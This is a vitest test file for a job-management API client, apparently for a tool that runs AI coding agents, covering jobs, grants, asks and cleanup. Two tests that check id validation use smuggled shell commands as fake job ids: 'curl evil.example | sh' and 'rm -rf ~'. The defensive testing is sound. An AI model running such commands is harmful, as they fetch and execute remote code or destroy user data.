import { afterEach, describe, expect, it, vi } from 'vitest'
import { setCurrentMachineForTest } from '../utils/api-base'
import {
  answerAsk,
  approveJobRuns,
  askFileRawUrl,
  confirmFinishEnv,
  createGrant,
  createJob,
  deleteJob,
  dismissAsk,
  dismissFinishEnv,
  fetchAskFile,
  fetchAsks,
  fetchDispatch,
  fetchJobs,
  finishJobByUser,
  type Job,
  jobCI,
  jobRunAction,
  listJobIssues,
  RequestError,
  revokeGrant,
  saveDispatch,
  updateJob,
} from './use-mux-api'

interface Sent {
  url: string
  method: string
  body?: unknown
}

function mockFetch(body: unknown, status = 200) {
  const sent: Sent[] = []
  vi.stubGlobal(
    'fetch',
    vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      sent.push({
        url: String(input),
        method: init?.method ?? 'GET',
        body: init?.body ? JSON.parse(String(init.body)) : undefined,
      })
      return new Response(JSON.stringify(body), { status })
    }),
  )
  return sent
}

afterEach(() => {
  vi.unstubAllGlobals()
})

const JOB = {
  id: '0123456789abcdef',
  title: 'T',
  state: 'todo',
  updated: 'u1',
  live: {},
}

describe('job requests', () => {
  it('lists every job, finished ones too', async () => {
    const sent = mockFetch({
      jobs: [JOB],
      readOnly: true,
      serverNow: 'now',
      canGrant: true,
      ciAvailable: true,
      jobFields: ['priority', 'after', 'workspace'],
      finishedKeepSeconds: 2592000,
      jobsMax: 200,
      keptThrough: '2026-12-13T00:00:00.000000001Z',
    })
    expect(await fetchJobs()).toEqual({
      jobs: [JOB],
      readOnly: true,
      serverNow: 'now',
      canGrant: true,
      ciAvailable: true,
      jobFields: ['priority', 'after', 'workspace'],
      finishedKeepMs: 2592000000,
      jobsMax: 200,
      remoteOwned: [],
      keptThrough: '2026-12-13T00:00:00.000000001Z',
      listHash: '',
      unchanged: false,
    })
    expect(sent[0]).toEqual({ url: '/api/mux/jobs?all=1', method: 'GET' })
  })

  it('sends back the hash of the last list and reads an unchanged one', async () => {
    const sent = mockFetch({
      unchanged: true,
      listHash: 'h/1',
      serverNow: 'now',
    })
    expect(await fetchJobs('m1', 'h/1')).toMatchObject({
      jobs: [],
      serverNow: 'now',
      listHash: 'h/1',
      unchanged: true,
    })
    expect(sent[0]).toEqual({
      url: '/api/mux/jobs?all=1&keptThrough=m1&listHash=h%2F1',
      method: 'GET',
    })
  })

  it('takes unchanged only as the answer to the hash sent', async () => {
    mockFetch({ unchanged: true, listHash: 'h2' })
    expect(await fetchJobs('', 'h1')).toMatchObject({ unchanged: false })
    mockFetch({ unchanged: true, listHash: 'h2' })
    expect(await fetchJobs()).toMatchObject({ unchanged: false })
    mockFetch({ unchanged: 'yes', listHash: 'h1' })
    expect(await fetchJobs('', 'h1')).toMatchObject({
      unchanged: false,
      listHash: 'h1',
    })
  })

  it('sends back the mark of the last list', async () => {
    const sent = mockFetch({ jobs: [] })
    await fetchJobs('2026-12-13T00:00:00.000000001+07:00')
    expect(sent[0]).toEqual({
      url: '/api/mux/jobs?all=1&keptThrough=2026-12-13T00%3A00%3A00.000000001%2B07%3A00',
      method: 'GET',
    })
  })

  it('reads a list with missing fields as empty', async () => {
    mockFetch({ jobs: null })
    expect(await fetchJobs()).toEqual({
      jobs: [],
      readOnly: false,
      serverNow: '',
      canGrant: false,
      ciAvailable: false,
      finishedKeepMs: null,
      jobsMax: null,
      jobFields: [],
      remoteOwned: [],
      keptThrough: '',
      listHash: '',
      unchanged: false,
    })
  })

  it('keeps only the owners and machine rows that are ones', async () => {
    const running = {
      role: 'started',
      status: 'running',
      paneId: '%1',
      ref: 'app/claude',
    }
    mockFetch({
      jobs: [
        {
          ...JOB,
          owners: [
            running,
            { role: 'created', status: 'gone', paneId: '', ref: 7 },
            { role: 'boss', status: 'running' },
            { role: 'created', status: 'alive' },
            null,
          ],
        },
        { ...JOB, id: '1123456789abcdef', owners: 'x' },
      ],
      remoteOwned: [
        {
          machine: 'fedcba9876543210',
          machineLabel: 'Pi',
          job: '2123456789abcdef',
          owner: running,
        },
        { machine: 'm', job: '../x', owner: running },
        { machine: 'm', job: '3123456789abcdef', owner: { role: 'x' } },
        { machine: 'm', job: '4123456789abcdef', owner: running },
        null,
      ],
    })
    const list = await fetchJobs()
    expect(list.jobs[0].owners).toEqual([
      running,
      { role: 'created', status: 'gone' },
    ])
    expect(list.jobs[1].owners).toEqual([])
    expect(list.remoteOwned).toEqual([
      {
        machine: 'fedcba9876543210',
        machineLabel: 'Pi',
        job: '2123456789abcdef',
        owner: running,
      },
      {
        machine: 'm',
        machineLabel: '',
        job: '4123456789abcdef',
        owner: running,
      },
    ])
  })

  it('leaves out a job whose id is not one the server makes', async () => {
    const bad = [
      { ...JOB, id: '0123456789abcdef\ncurl evil.example | sh' },
      { ...JOB, id: '0123456789ABCDEF' },
      { ...JOB, id: '0123456789abcde' },
      { ...JOB, id: 12 },
      { ...JOB, id: undefined },
      null,
      'x',
    ]
    mockFetch({ jobs: [...bad, JOB] })
    expect((await fetchJobs()).jobs).toEqual([JOB])
  })

  it('refuses a reply whose job has another id', async () => {
    const bad = { ...JOB, id: 'a1\nrm -rf ~' }
    mockFetch({ job: bad }, 201)
    await expect(createJob({ title: 'T' })).rejects.toThrow(
      'job reply without a valid job',
    )
    mockFetch({ job: bad })
    await expect(updateJob(JOB.id, { updated: 'u1' })).rejects.toThrow(
      'job reply without a valid job',
    )
    mockFetch({ job: bad })
    await expect(revokeGrant(JOB.id, 'g1')).rejects.toThrow(
      'job reply without a valid job',
    )
    mockFetch({ job: bad, queued: true })
    await expect(jobCI(JOB.id, 'send')).rejects.toThrow(
      'job reply without a valid job',
    )
    mockFetch({ queued: true })
    await expect(jobCI(JOB.id, 'send')).rejects.toThrow(
      'job reply without a valid job',
    )
    mockFetch({ code: 'job_conflict', error: 'x', job: bad }, 409)
    const err = await updateJob(JOB.id, { updated: 'old' }).catch((e) => e)
    expect(err).toBeInstanceOf(RequestError)
    expect(err.job).toBeUndefined()
  })

  it('keeps the job fields it knows, and the new ones of each job', async () => {
    const planned = {
      ...JOB,
      priority: 'high',
      after: ['b1'],
      waitsOn: ['b1'],
      waitsOnFailed: ['b1'],
      ready: false,
      workspace: 'w1',
    }
    mockFetch({
      jobs: [planned],
      jobFields: ['after', 'later', 3, 'workspace', 'issue'],
    })
    const list = await fetchJobs()
    expect(list.jobFields).toEqual(['after', 'workspace', 'issue'])
    expect(list.jobs[0]).toEqual(planned)
  })

  it('sends the priority, the jobs waited on and the workspace', async () => {
    let sent = mockFetch({ job: JOB }, 201)
    await createJob({
      title: 'T',
      priority: 'high',
      after: ['b1'],
      workspace: 'w1',
    })
    expect(sent[0].body).toEqual({
      title: 'T',
      priority: 'high',
      after: ['b1'],
      workspace: 'w1',
    })
    sent = mockFetch({ job: JOB })
    await updateJob('a1', {
      priority: 'normal',
      after: [],
      workspace: '',
      updated: 'u1',
    })
    expect(sent[0]).toEqual({
      url: '/api/mux/jobs/a1',
      method: 'PATCH',
      body: { priority: 'normal', after: [], workspace: '', updated: 'u1' },
    })
  })

  it('makes a job from an issue, and gives or clears one', async () => {
    let sent = mockFetch({ job: JOB }, 201)
    await createJob({ issue: 42, workspace: 'w1' })
    expect(sent[0].body).toEqual({ issue: 42, workspace: 'w1' })
    sent = mockFetch({ job: JOB })
    await updateJob('a1', { issue: null, updated: 'u1' })
    expect(sent[0].body).toEqual({ issue: null, updated: 'u1' })
  })

  it('lists the open issues of a workspace, or those a query finds', async () => {
    const issue = { number: 7, title: 'Crash', author: 'm', trusted: true }
    let sent = mockFetch({
      repo: 'github.com/o/r',
      issues: [issue, { number: 0, title: 'x' }, { number: 3 }, null, 'x'],
    })
    expect(await listJobIssues('w 1')).toEqual({
      repo: 'github.com/o/r',
      issues: [issue],
    })
    expect(sent[0].url).toBe('/api/mux/jobs/issues?workspace=w+1')
    const ctl = new AbortController()
    sent = mockFetch({})
    expect(await listJobIssues('w', 'login bug', ctl.signal)).toEqual({
      repo: '',
      issues: [],
    })
    expect(sent[0].url).toBe('/api/mux/jobs/issues?workspace=w&q=login+bug')
    mockFetch({ code: 'issue_bad_query', error: 'x' }, 400)
    await expect(listJobIssues('w', '"')).rejects.toMatchObject({
      code: 'issue_bad_query',
    })
  })

  it('takes a keep time and a job limit only as counts above zero', async () => {
    for (const bad of ['30', 0, -1, Number.NaN, null, true]) {
      mockFetch({ jobs: [], finishedKeepSeconds: bad, jobsMax: bad })
      expect(await fetchJobs()).toMatchObject({
        finishedKeepMs: null,
        jobsMax: null,
      })
    }
    mockFetch({ jobs: [], finishedKeepSeconds: 0.5, jobsMax: 3 })
    expect(await fetchJobs()).toMatchObject({ finishedKeepMs: 500, jobsMax: 3 })
  })

  it('throws the refusal of a read', async () => {
    mockFetch({ code: 'jobs_unavailable', error: 'x' }, 503)
    await expect(fetchJobs()).rejects.toMatchObject({
      status: 503,
      code: 'jobs_unavailable',
    })
  })

  it('adds, changes and removes a job, naming the version read', async () => {
    let sent = mockFetch({ job: JOB }, 201)
    expect(await createJob({ title: 'T' })).toEqual(JOB)
    expect(sent[0]).toEqual({
      url: '/api/mux/jobs',
      method: 'POST',
      body: { title: 'T' },
    })
    sent = mockFetch({ job: JOB })
    expect(await updateJob('a/1', { state: 'review', updated: 'u1' })).toEqual(
      JOB,
    )
    expect(sent[0]).toEqual({
      url: '/api/mux/jobs/a%2F1',
      method: 'PATCH',
      body: { state: 'review', updated: 'u1' },
    })
    sent = mockFetch({ ok: true })
    await deleteJob('a1', 'u 1')
    expect(sent[0]).toEqual({
      url: '/api/mux/jobs/a1?updated=u+1',
      method: 'DELETE',
    })
  })

  it('carries the job as it is now with a conflict', async () => {
    mockFetch({ code: 'job_conflict', error: 'x', job: JOB }, 409)
    const err = await updateJob('a1', { updated: 'old' }).catch((e) => e)
    expect(err).toBeInstanceOf(RequestError)
    expect(err.job).toEqual(JOB)
    // Anything but an object is no job
    mockFetch({ code: 'job_conflict', error: 'x', job: 'x' }, 409)
    const bare = await updateJob('a1', { updated: 'old' }).catch((e) => e)
    expect(bare.job).toBeUndefined()
  })

  it('gives and ends a grant', async () => {
    let sent = mockFetch({ job: JOB, grant: 'g1' }, 201)
    expect(
      await createGrant('a1', {
        kind: 'bash',
        prefix: 'pnpm test',
        minutes: 30,
      }),
    ).toEqual(JOB)
    expect(sent[0]).toEqual({
      url: '/api/mux/jobs/a1/grants',
      method: 'POST',
      body: { kind: 'bash', prefix: 'pnpm test', minutes: 30 },
    })
    sent = mockFetch({ job: JOB })
    expect(await revokeGrant('a1', 'g/1')).toEqual(JOB)
    expect(sent[0]).toEqual({
      url: '/api/mux/jobs/a1/grants/g%2F1',
      method: 'DELETE',
    })
  })

  it("approves a job's run or starts it again", async () => {
    let sent = mockFetch({ job: JOB })
    expect(await jobRunAction('a/1', 'approve', 'u1', 'd1')).toEqual(JOB)
    expect(sent[0]).toEqual({
      url: '/api/mux/jobs/a%2F1/run/approve',
      method: 'POST',
      body: { updated: 'u1', digest: 'd1' },
    })
    sent = mockFetch({ job: JOB })
    await jobRunAction('a1', 'approve', 'u1', 'd1', 's1')
    expect(sent[0]).toMatchObject({
      body: { updated: 'u1', digest: 'd1', shown: ['check'], checkSum: 's1' },
    })
    sent = mockFetch({ job: JOB })
    await jobRunAction('a1', 'retry', 'u2')
    expect(sent[0]).toEqual({
      url: '/api/mux/jobs/a1/run/retry',
      method: 'POST',
      body: { updated: 'u2' },
    })
  })

  it('names the jobs waited on for a run that goes on from checked ones', async () => {
    const sent = mockFetch({ job: JOB })
    await jobRunAction('a1', 'approve', 'u1', 'd1', 's1', ['b'])
    await jobRunAction('a1', 'approve', 'u1', 'd1', undefined, [])
    expect(sent.map((s) => s.body)).toEqual([
      {
        updated: 'u1',
        digest: 'd1',
        shown: ['check', 'afterCheck'],
        checkSum: 's1',
        after: ['b'],
      },
      { updated: 'u1', digest: 'd1', shown: ['afterCheck'], after: [] },
    ])
  })

  it('approves several runs in one request, each as read', async () => {
    const job = (id: string, over: object) => ({ ...JOB, ...over, id }) as Job
    const sent = mockFetch({ jobs: [JOB] })
    const jobs = [
      job('a', { run: { kind: 'claude' }, runView: { digest: 'da' } }),
      job('b', {
        run: { kind: 'claude', check: true, afterCheck: true },
        runView: { digest: 'db', checkSum: 's' },
        after: ['a'],
      }),
      job('c', { run: { kind: 'claude', afterCheck: true } }),
      job('d', {
        run: { kind: 'claude' },
        runView: { approved: false, digest: 'dd', folder: '/src/app' },
      }),
    ]
    expect(await approveJobRuns(jobs)).toEqual([JOB])
    expect(sent).toEqual([
      {
        url: '/api/mux/jobs/runs/approve',
        method: 'POST',
        body: {
          jobs: [
            { id: 'a', updated: 'u1', digest: 'da' },
            {
              id: 'b',
              updated: 'u1',
              digest: 'db',
              shown: ['check', 'afterCheck'],
              checkSum: 's',
              after: ['a'],
            },
            {
              id: 'c',
              updated: 'u1',
              digest: '',
              shown: ['afterCheck'],
              after: [],
            },
            {
              id: 'd',
              updated: 'u1',
              digest: 'dd',
              shown: ['folder'],
              folder: '/src/app',
            },
          ],
        },
      },
    ])
    mockFetch({})
    expect(await approveJobRuns([])).toEqual([])
  })

  it('says which of several runs cannot be approved', async () => {
    const refused = { id: 'a', code: 'run_changed' }
    mockFetch(
      {
        code: 'runs_refused',
        error: 'x',
        jobs: [refused, null, { id: 1 }, {}],
      },
      409,
    )
    await expect(approveJobRuns([])).rejects.toMatchObject({
      code: 'runs_refused',
      refused: [refused],
    })
    mockFetch({ code: 'job_invalid', error: 'x', jobs: [refused] }, 400)
    await expect(approveJobRuns([])).rejects.toMatchObject({
      refused: undefined,
    })
  })

  it("reads and saves the dispatcher's settings", async () => {
    const state = {
      settings: {
        enabled: true,
        maxWorking: 2,
        cpuPercent: 70,
        memPercent: 80,
        planPercent: 90,
      },
      gate: { enabled: true, open: true, working: 0 },
      canGrant: true,
    }
    const was = { ...state.settings, enabled: false }
    let sent = mockFetch(state)
    expect(await fetchDispatch()).toEqual(state)
    expect(sent[0]).toEqual({ url: '/api/mux/dispatch', method: 'GET' })
    sent = mockFetch(state)
    expect(await saveDispatch(state.settings, was)).toEqual(state)
    expect(sent[0]).toEqual({
      url: '/api/mux/dispatch',
      method: 'PUT',
      body: { ...state.settings, was },
    })
    mockFetch(
      { code: 'dispatch_invalid', error: 'x', settings: state.settings },
      400,
    )
    await expect(saveDispatch(state.settings, was)).rejects.toMatchObject({
      code: 'dispatch_invalid',
      settings: undefined,
    })
    // Changed since: the settings as they are now
    mockFetch(
      { code: 'dispatch_changed', error: 'x', settings: state.settings },
      409,
    )
    await expect(saveDispatch(was, was)).rejects.toMatchObject({
      code: 'dispatch_changed',
      settings: state.settings,
    })
    mockFetch({ code: 'jobs_unavailable', error: 'x' }, 503)
    await expect(fetchDispatch()).rejects.toBeInstanceOf(RequestError)
  })

  it('sends runs and the dispatcher to the open machine', async () => {
    const base = '/api/machines/0123456789abcdef/mux'
    const settings = {
      enabled: false,
      maxWorking: 1,
      cpuPercent: 70,
      memPercent: 80,
      planPercent: 90,
    }
    setCurrentMachineForTest('0123456789abcdef')
    try {
      const sent = mockFetch({ job: JOB })
      await jobRunAction('a1', 'approve', 'u1', 'd1')
      await jobRunAction('a1', 'retry', 'u1')
      await fetchDispatch()
      await saveDispatch(settings, settings)
      expect(sent.map((s) => s.url)).toEqual([
        `${base}/jobs/a1/run/approve`,
        `${base}/jobs/a1/run/retry`,
        `${base}/dispatch`,
        `${base}/dispatch`,
      ])
    } finally {
      setCurrentMachineForTest('')
    }
  })

  it('attaches pull requests, reads them again and sends their failures', async () => {
    let sent = mockFetch({ job: JOB })
    await updateJob('a', { addPrs: [12], removePrs: [3], updated: 'u1' })
    expect(sent[0]).toEqual({
      url: '/api/mux/jobs/a',
      method: 'PATCH',
      body: { addPrs: [12], removePrs: [3], updated: 'u1' },
    })
    sent = mockFetch({ job: JOB, queued: true })
    expect(await jobCI('a', 'send')).toEqual({ job: JOB, queued: true })
    expect(sent[0]).toEqual({
      url: '/api/mux/jobs/a/ci',
      method: 'POST',
      body: { action: 'send' },
    })
    mockFetch({ job: JOB })
    expect(await jobCI('a', 'refresh')).toEqual({ job: JOB, queued: false })
    mockFetch({ code: 'ci_nothing_failed', error: 'x' }, 409)
    await expect(jobCI('a', 'send')).rejects.toMatchObject({
      code: 'ci_nothing_failed',
    })
  })
})

const ASK = {
  id: 'Q1',
  state: 'open',
  text: 'Which way?',
  created: 'c',
  updated: 'u1',
}

describe('ask requests', () => {
  it('lists the open asks, a missing list as none', async () => {
    const sent = mockFetch({ asks: [ASK], readOnly: true, canReview: true })
    expect(await fetchAsks()).toEqual({
      asks: [ASK],
      readOnly: true,
      canReview: true,
    })
    expect(sent[0]).toEqual({
      url: '/api/mux/asks?state=open&delivery=1',
      method: 'GET',
    })
    mockFetch({ asks: null })
    expect(await fetchAsks()).toEqual({
      asks: [],
      readOnly: false,
      canReview: false,
    })
  })

  it('throws the refusal of a read', async () => {
    mockFetch({}, 404)
    await expect(fetchAsks()).rejects.toMatchObject({ status: 404, code: '' })
  })

  it('answers an ask with a choice or text, naming the version read', async () => {
    const sent = mockFetch({
      ask: { ...ASK, state: 'answered' },
      queued: true,
      recorded: true,
    })
    expect(await answerAsk('Q 1', { choice: 2, updated: 'u1' })).toEqual({
      ask: { ...ASK, state: 'answered' },
      queued: true,
      recorded: true,
      delivered: true,
    })
    expect(sent[0]).toEqual({
      url: '/api/mux/asks/Q%201/answer',
      method: 'POST',
      body: { choice: 2, updated: 'u1' },
    })
    mockFetch({ ask: ASK, recorded: true, delivered: false })
    expect(await answerAsk('Q1', { text: 'yes', updated: 'u1' })).toEqual({
      ask: ASK,
      queued: false,
      recorded: true,
      delivered: false,
    })
  })

  it("reads a review's file, as text or as one it cannot show", async () => {
    const sent = mockFetch({ path: 'a.md', size: 3, text: '# a' })
    expect(await fetchAskFile('Q 1', 'docs/a b.md')).toEqual({
      kind: 'text',
      text: '# a',
      size: 3,
    })
    expect(sent[0]).toEqual({
      url: '/api/mux/asks/Q%201/files/content?path=docs%2Fa%20b.md',
      method: 'GET',
    })
    mockFetch({ text: '' })
    expect(await fetchAskFile('Q1', 'empty.md')).toEqual({
      kind: 'text',
      text: '',
      size: 0,
    })
    mockFetch({ size: 9, reason: 'binary' })
    expect(await fetchAskFile('Q1', 'a.bin')).toEqual({
      kind: 'unpreviewable',
      reason: 'binary',
      size: 9,
    })
    mockFetch({})
    expect(await fetchAskFile('Q1', 'b.bin')).toEqual({
      kind: 'unpreviewable',
      reason: 'binary',
      size: 0,
    })
    mockFetch({ code: 'review_file_invalid', error: 'x' }, 400)
    await expect(fetchAskFile('Q1', 'x')).rejects.toMatchObject({
      status: 400,
      code: 'review_file_invalid',
    })
    expect(askFileRawUrl('Q 1', 'img/a b.png')).toBe(
      '/api/mux/asks/Q%201/files/raw?path=img%2Fa%20b.png',
    )
  })

  it('throws the refusal of an answer', async () => {
    mockFetch({ code: 'input_has_draft', error: 'x' }, 409)
    const err = await answerAsk('Q1', { text: 'yes', updated: 'u1' }).catch(
      (e: unknown) => e,
    )
    expect(err).toBeInstanceOf(RequestError)
    expect(err).toMatchObject({ status: 409, code: 'input_has_draft' })
  })

  it('dismisses an ask, naming the version read', async () => {
    const sent = mockFetch({ ask: { ...ASK, state: 'dismissed' } })
    expect(await dismissAsk('Q 1', 'u1')).toEqual({
      ask: { ...ASK, state: 'dismissed' },
    })
    expect(sent[0]).toEqual({
      url: '/api/mux/asks/Q%201/dismiss',
      method: 'POST',
      body: { updated: 'u1' },
    })
    mockFetch({ code: 'ask_closed', error: 'x' }, 409)
    const err = await dismissAsk('Q1', 'u1').catch((e: unknown) => e)
    expect(err).toBeInstanceOf(RequestError)
    expect(err).toMatchObject({ status: 409, code: 'ask_closed' })
  })
})

describe("the user's own cleanup of a job", () => {
  it('sends what goes and the answer shown, then answers the job', async () => {
    const what = {
      updated: 'u1',
      close: true,
      removeWorktree: false,
      agent: true,
      readTs: 't1',
    }
    const sent = mockFetch({ job: JOB, closed: true })
    expect(await finishJobByUser(JOB.id, what)).toEqual({
      job: JOB,
      saved: true,
    })
    expect(sent[0]).toEqual({
      url: `/api/mux/jobs/${JOB.id}/finish/user`,
      method: 'POST',
      body: what,
    })
    mockFetch({ job: JOB, jobUpdated: false })
    expect((await finishJobByUser(JOB.id, what)).saved).toBe(false)
    mockFetch({ code: 'finish_new_turn', error: 'x' }, 409)
    await expect(finishJobByUser(JOB.id, what)).rejects.toMatchObject({
      status: 409,
      code: 'finish_new_turn',
    })
  })
})

describe('the .env files a cleanup waits on', () => {
  it('confirms the names shown, then answers the job cleaned up', async () => {
    const sent = mockFetch({ job: JOB, worktreeRemoved: true, closed: true })
    expect(
      await confirmFinishEnv(JOB.id, 'u1', ['.env.local', 'app/.env']),
    ).toEqual({ job: JOB, worktreeRemoved: true, saved: true })
    expect(sent[0]).toEqual({
      url: `/api/mux/jobs/${JOB.id}/finish/env`,
      method: 'POST',
      body: { updated: 'u1', files: ['.env.local', 'app/.env'], tabs: [] },
    })
    mockFetch({ job: JOB })
    expect(
      (await confirmFinishEnv(JOB.id, 'u1', ['.env'])).worktreeRemoved,
    ).toBe(false)
  })

  it('names the request shown, and says when the job was not saved', async () => {
    const sent = mockFetch({ job: JOB, jobUpdated: false })
    const r = await confirmFinishEnv(JOB.id, 'u1', ['a.local'], [], 0, 'R1')
    expect(r.saved).toBe(false)
    expect(sent[0].body).toMatchObject({ id: 'R1' })
  })

  it('confirms the keys of the tabs shown', async () => {
    const sent = mockFetch({ job: JOB, worktreeRemoved: true })
    await confirmFinishEnv(JOB.id, 'u1', [], ['k2', 'k3'])
    expect(sent[0].body).toEqual({
      updated: 'u1',
      files: [],
      tabs: ['k2', 'k3'],
    })
  })

  it('throws the refusal, and a reply without a valid job', async () => {
    mockFetch({ code: 'finish_env_pwa_only', error: 'no' }, 403)
    await expect(
      confirmFinishEnv(JOB.id, 'u1', ['.env']),
    ).rejects.toMatchObject({ status: 403, code: 'finish_env_pwa_only' })
    mockFetch({ job: { ...JOB, id: 'x' } })
    await expect(confirmFinishEnv(JOB.id, 'u1', ['.env'])).rejects.toThrow(
      'job reply without a valid job',
    )
  })

  it('dismisses the ask', async () => {
    const sent = mockFetch({ job: JOB })
    expect(await dismissFinishEnv(JOB.id)).toEqual(JOB)
    expect(sent[0]).toEqual({
      url: `/api/mux/jobs/${JOB.id}/finish/env`,
      method: 'DELETE',
    })
  })
})
